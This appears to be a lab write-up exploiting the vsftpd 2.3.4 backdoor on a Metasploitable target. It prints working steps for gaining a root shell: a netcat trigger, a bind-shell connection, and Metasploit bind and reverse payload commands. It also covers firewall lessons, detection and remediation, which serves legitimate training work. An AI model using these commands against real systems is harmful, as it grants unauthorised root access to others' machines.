# Write-up 01 — vsftpd 2.3.4 Backdoor (CVE-2011-2523)

| | |
|---|---|
| **Target** | VULN01 (Metasploitable 2), `10.10.30.10`, LAN_VULN |
| **Attacker** | KALI01, `10.10.20.10`, LAN_ATTACK |
| **Service** | FTP — vsftpd 2.3.4 on TCP/21 |
| **Vulnerability** | Malicious backdoor planted in the vsftpd 2.3.4 source tarball (CVE-2011-2523) |
| **Impact** | Unauthenticated remote root shell |
| **Result** | `uid=0(root)` on VULN01 via two independent methods |

> Lab note: everything runs on isolated VirtualBox internal networks on a single host.
> LAN_VULN has no internet access and no route to anything except through FW01.

## 1. Target

The goal is a full compromise of the FTP service on VULN01 and a comparison of two
delivery techniques (manual vs Metasploit, bind vs reverse shell) to understand how the
lab's network segmentation changes what works.

## 2. Reconnaissance

From Kali, a version scan of the target (see `recon-services.txt`):

```
$ sudo nmap -sV -sC -p 21 10.10.30.10
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
```

Two findings:

- **vsftpd 2.3.4** — the exact version carrying the well-known backdoor.
- Anonymous FTP login is allowed (a separate misconfiguration, not used here).

## 3. The vulnerability

In July 2011 the vsftpd master download site was compromised and a backdoor was added to
the **source code** of version 2.3.4. The backdoor is triggered by the *username* at
login, not by any password:

> If the FTP username contains the sequence `:)` (a smiley), the server opens a root
> shell (a **bind shell**) listening on TCP port **6200**.

This is a textbook **software supply-chain attack**: the vulnerability is not a bug in
the logic of vsftpd but malicious code inserted into the distribution that users
downloaded and trusted.

## 4. Exploitation

### Method A — Manual (netcat), bind shell

Two terminals. The first triggers the backdoor; the second connects to the shell it opens.

**Terminal 1 — trigger** (any username ending in `:)`, any password):

```
$ nc 10.10.30.10 21
220 (vsFTPd 2.3.4)
USER pwn:)
331 Please specify the password.
PASS pwn
<hangs here — the backdoor is now spawning the shell on 6200>
```

**Terminal 2 — connect to the backdoor on 6200:**

```
$ nc 10.10.30.10 6200
id
uid=0(root) gid=0(root)
whoami
root
uname -a
Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux
```

Root shell obtained, no credentials used.

![Manual exploitation: left terminal triggers the backdoor via FTP (USER pwn:)), right terminal connects to the bind shell on 6200 and runs id → uid=0(root)](../screenshots/phase4-vsftpd-manual-nc.webp)

### Method B — Metasploit

```
msf > use exploit/unix/ftp/vsftpd_234_backdoor
msf exploit(vsftpd_234_backdoor) > set RHOSTS 10.10.30.10
msf exploit(vsftpd_234_backdoor) > check
[+] 10.10.30.10:21 - The target appears to be vulnerable. vsftpd 2.3.4 banner detected
```

On this Kali (Metasploit 6.x) the module defaults to a **reverse** meterpreter payload,
which failed — see the next section for why. A **bind** payload succeeded:

```
msf exploit(vsftpd_234_backdoor) > set PAYLOAD cmd/unix/bind_perl
msf exploit(vsftpd_234_backdoor) > run
[+] 10.10.30.10:21 - Backdoor service has been spawned, handling...
[*] Started bind TCP handler against 10.10.30.10:4444
[*] Command shell session 1 opened (10.10.20.10:43761 -> 10.10.30.10:4444)

id
uid=0(root) gid=0(root)
uname -a
Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux
```

![Metasploit: the reverse_perl payload spawns the backdoor but creates no session (blocked by the firewall); switching to the bind_perl payload opens session 1 on 4444 with id → uid=0(root)](../screenshots/phase4-vsftpd-msf-bind.webp)

## 5. Key lesson — the firewall blocks reverse shells

Every **reverse** payload failed with the same result, while the backdoor itself always
spawned:

```
msf exploit(vsftpd_234_backdoor) > set PAYLOAD cmd/unix/reverse_perl
msf exploit(vsftpd_234_backdoor) > set LHOST 10.10.20.10
msf exploit(vsftpd_234_backdoor) > run
[+] 10.10.30.10:21 - Backdoor has been spawned!
[*] Exploit completed, but no session was created.
```

The reason is the lab's network design, not the exploit:

| Shell type | Connection direction | Allowed by FW01? |
|---|---|---|
| Bind (manual nc → 6200, or `cmd/unix/bind_perl`) | KALI01 → VULN01 | Yes — rule `LAN_ATTACK → LAN_VULN: allow` |
| Reverse (meterpreter / `reverse_perl` back to 4444) | VULN01 → KALI01 | **No** — rule `LAN_VULN → any: block` |

VULN01 lives in LAN_VULN, whose firewall rule blocks **all outbound** traffic. The
backdoor opens fine (an inbound connection from Kali), but the target can never call back
out to the attacker, so every reverse shell dies.

**Red team takeaway:** know the target's egress rules before choosing a payload; in a
segmented network a bind shell may be the only option.

**Blue team takeaway:** egress filtering on a sensitive segment defeats the C2 callback
that most reverse shells and real malware rely on — a strong, cheap control.

## 6. Detection (blue team)

- A listener appearing on an unusual port (**6200**, or the payload's bind port) right
  after an FTP session.
- FTP logs showing a username containing `:)`.
- On a sensitive segment, **blocked outbound connection attempts** in the firewall log
  (here, VULN01 → Kali on 4444 would be logged and dropped by FW01) — a signal that
  something on the host is trying to call out.

## 7. Root cause and remediation

- **Root cause:** a trojanised source tarball (supply-chain compromise). The running
  version advertises `2.3.4`, the compromised release.
- **Remediation:**
  - Remove / replace vsftpd 2.3.4 with a clean, vendor-signed package.
  - **Verify downloads** against published checksums and GPG signatures before installing
    — the control that would have caught the original backdoor.
  - Disable anonymous FTP; prefer FTPS/SFTP over plaintext FTP.
  - Keep **egress filtering** on sensitive segments (already in place here).

## 8. Summary

Unauthenticated remote root was achieved on VULN01 through the vsftpd 2.3.4 backdoor,
both by hand and with Metasploit. The exercise also demonstrated, with evidence, that the
lab's firewall segmentation blocks reverse shells from the vulnerable segment — forcing
the use of bind shells and proving the value of egress filtering.
